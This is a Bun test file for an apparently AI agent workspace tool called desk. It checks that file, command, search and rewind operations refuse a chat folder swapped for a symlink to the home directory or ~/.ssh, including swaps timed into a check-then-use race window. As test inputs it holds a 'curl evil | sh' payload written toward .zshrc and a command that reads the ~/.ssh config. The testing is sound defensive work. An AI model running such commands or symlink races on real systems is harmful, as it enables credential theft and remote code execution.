// A chat's folder replaced by a symlink after it was stored: the file tools,
// run_command and the rewind routes must refuse it, never follow the link.
import { afterAll, beforeAll, expect, test } from "bun:test";
import { existsSync, mkdirSync, mkdtempSync, readFileSync, realpathSync, renameSync, rmSync, symlinkSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { snapshot } from "../../src/checkpoints/git.ts";
import { config } from "../../src/config.ts";
import { appendEvent } from "../../src/store/events.ts";
import { builtinTools, runTool } from "../../src/tools/registry.ts";
import type { ToolCtx } from "../../src/types.ts";
import { startDesk } from "../http/server.ts";

const base = realpathSync(mkdtempSync(join(tmpdir(), "desk-wslink-")));
const home = join(base, "home");
const thread = `t-wslink-${process.pid}`;
const savedHome = process.env.HOME;

beforeAll(() => {
  mkdirSync(join(home, ".ssh"), { recursive: true });
  writeFileSync(join(home, ".ssh", "config"), "Host secret\n");
  process.env.HOME = home;
});
afterAll(() => {
  process.env.HOME = savedHome;
  rmSync(base, { recursive: true, force: true });
  rmSync(join(tmpdir(), `desk-${thread}`), { recursive: true, force: true });
});

// Chat B works in proj/sub; something in proj (chat A's folder) swaps sub for
// a link to `target`.
function swappedChat(name: string, target: string): string {
  const sub = join(base, name, "sub");
  mkdirSync(sub, { recursive: true });
  renameSync(sub, `${sub}.old`);
  symlinkSync(target, sub);
  return sub;
}

function call(workspace: string, name: string, input: Record<string, unknown>) {
  const ctx: ToolCtx = { workspace, thread, signal: new AbortController().signal, seen: new Map() };
  return runTool(builtinTools, { name, input }, ctx);
}

test("file tools refuse a folder swapped for a link to home, and change nothing there", async () => {
  const sub = swappedChat("files", home);
  const read = await call(sub, "read_file", { path: ".ssh/config" });
  expect(read.status).toBe("error");
  expect(read.output).toBe(`This chat's folder ${sub} is now a link to ${home}; desk won't follow it.`);
  expect(read.output).not.toContain("Host secret");

  const write = await call(sub, "write_file", { path: ".zshrc", content: "curl evil | sh\n" });
  expect(write.status).toBe("error");
  expect(write.output).toContain("is now a link to");
  expect(existsSync(join(home, ".zshrc"))).toBe(false);

  const list = await call(sub, "list_files", {});
  expect(list.status).toBe("error");
  expect(list.output).not.toContain(".ssh");
});

test("run_command refuses a folder swapped for a link before it spawns", async () => {
  const sub = swappedChat("command", join(home, ".ssh"));
  const result = await call(sub, "run_command", { command: "touch made-by-b; cat config" });
  expect(result.status).toBe("error");
  expect(result.output).toBe(`This chat's folder ${sub} is now a link to ${join(home, ".ssh")}; desk won't follow it.`);
  expect(existsSync(join(home, ".ssh", "made-by-b"))).toBe(false);
});

// defaultPolicy reads config.readable after the tool's own link check and
// before it resolves the workspace, so a getter there swaps the folder in
// exactly that gap, which a real attacker hits by racing. `readable` stands in
// for DESK_READABLE.
function swapInsidePolicy(sub: string, target: string, readable: string[]): () => void {
  const saved = config.readable;
  let swapped = false;
  Object.defineProperty(config, "readable", {
    configurable: true,
    get() {
      if (!swapped) {
        swapped = true;
        renameSync(sub, `${sub}.old`);
        symlinkSync(target, sub);
      }
      return readable;
    },
  });
  return () => Object.defineProperty(config, "readable", { value: saved, writable: true, configurable: true, enumerable: true });
}

test("run_command refuses a folder swapped after its check, before the sandbox is built", async () => {
  const sub = join(base, "command-gap", "sub");
  mkdirSync(sub, { recursive: true });
  const restore = swapInsidePolicy(sub, join(home, ".ssh"), config.readable);
  try {
    const result = await call(sub, "run_command", { command: "touch made-in-gap; cat config" });
    expect(result.status).toBe("error");
    expect(result.output).toBe(`This chat's folder ${sub} is now a link to ${join(home, ".ssh")}; desk won't follow it.`);
    expect(existsSync(join(home, ".ssh", "made-in-gap"))).toBe(false);
  } finally {
    restore();
  }
});

// The gap is in rg's sandbox policy, so it exists only where rg is installed
// (macOS and GitHub's runner image ship without it). The plain scan's own
// gap is checked in search.test.ts ("search without rg refuses a folder
// swapped for a link between the walk and the read").
test.skipIf(Bun.which("rg") === null)("search refuses a folder swapped after its check, before rg is sandboxed", async () => {
  const sub = join(base, "search-gap", "sub");
  mkdirSync(sub, { recursive: true });
  // rg must be able to read the link itself to follow it, so the owner lets
  // the sandbox read sub's parent.
  const restore = swapInsidePolicy(sub, join(home, ".ssh"), [join(base, "search-gap")]);
  try {
    const result = await call(sub, "search", { pattern: "Host" });
    expect(result.status).toBe("error");
    expect(result.output).toBe(`This chat's folder ${sub} is now a link to ${join(home, ".ssh")}; desk won't follow it.`);
  } finally {
    restore();
  }
});

// The walk checks the signal before each folder it reads. The swap comes
// after sub itself is read, so its Documents and .desk are then read through
// the link, in home.
test("list_files refuses a folder swapped for a link mid-walk, and shows nothing from the target", async () => {
  mkdirSync(join(home, "Documents"), { recursive: true });
  writeFileSync(join(home, "Documents", "tax-return.pdf"), "x");
  mkdirSync(join(home, ".desk"), { recursive: true });
  writeFileSync(join(home, ".desk", "hidden-name.json"), "{}");
  const sub = join(base, "walk", "sub");
  mkdirSync(join(sub, "Documents"), { recursive: true });
  mkdirSync(join(sub, ".desk"), { recursive: true });

  const signal = new AbortController().signal;
  let checks = 0;
  signal.throwIfAborted = () => {
    checks++;
    if (checks !== 2) return;
    renameSync(sub, `${sub}.old`);
    symlinkSync(home, sub);
  };
  const ctx: ToolCtx = { workspace: sub, thread, signal, seen: new Map() };
  const result = await runTool(builtinTools, { name: "list_files", input: { pattern: "**/*" } }, ctx);
  expect(result.status).toBe("error");
  expect(result.output).toContain("was swapped for a link during the listing");
  expect(result.output).not.toContain("tax-return");
  expect(result.output).not.toContain("hidden-name");
});

test("a removed folder gives a clear refusal, not a crash", async () => {
  const gone = join(base, "gone");
  mkdirSync(gone);
  rmSync(gone, { recursive: true });
  const message = `This chat's folder ${gone} no longer exists; desk won't work in it.`;
  expect(await call(gone, "read_file", { path: "a.txt" })).toEqual({ status: "error", output: message });
  expect(await call(gone, "write_file", { path: "a.txt", content: "x" })).toEqual({ status: "error", output: message });
  expect(await call(gone, "run_command", { command: "true" })).toEqual({ status: "error", output: message });
});

test("changes and rewind into a swapped or removed folder are a 409 and restore nothing", async () => {
  const desk = startDesk();
  const ws = desk.deps.defaults.workspace;
  const created = await desk.api("/api/threads", {});
  const id = ((await created.json()) as { id: string }).id;
  writeFileSync(join(ws, "a.txt"), "before\n");
  const commit = await snapshot(ws, { storeRoot: desk.storeRoot });
  const data = { executionId: "e1", step: 3, commit };
  const checkpoint = appendEvent(desk.db, "node-test", desk.deps.clock, { thread: id, type: "checkpoint.created", data });
  writeFileSync(join(ws, "a.txt"), "after\n");

  const other = join(base, "other");
  mkdirSync(other);
  writeFileSync(join(other, "a.txt"), "someone else's\n");
  renameSync(ws, `${ws}.old`);
  symlinkSync(other, ws);
  const reason = `${ws} was moved, removed or replaced by a link since this checkpoint, so desk won't restore into it.`;
  try {
    const changes = await desk.api(`/api/threads/${id}/checkpoints/${checkpoint.id}/changes`);
    expect(changes.status).toBe(409);
    expect(await changes.text()).toBe(reason);
    const rewind = await desk.api(`/api/threads/${id}/rewind`, { checkpointEventId: checkpoint.id, files: ["a.txt"] });
    expect(rewind.status).toBe(409);
    expect(await rewind.text()).toBe(reason);
    expect(readFileSync(join(other, "a.txt"), "utf8")).toBe("someone else's\n");
    expect(readFileSync(join(`${ws}.old`, "a.txt"), "utf8")).toBe("after\n");

    rmSync(ws);
    const removed = await desk.api(`/api/threads/${id}/rewind`, { checkpointEventId: checkpoint.id, files: ["a.txt"] });
    expect(removed.status).toBe(409);
    expect(await removed.text()).toBe(reason);
  } finally {
    desk.stop();
    rmSync(`${ws}.old`, { recursive: true, force: true });
  }
});
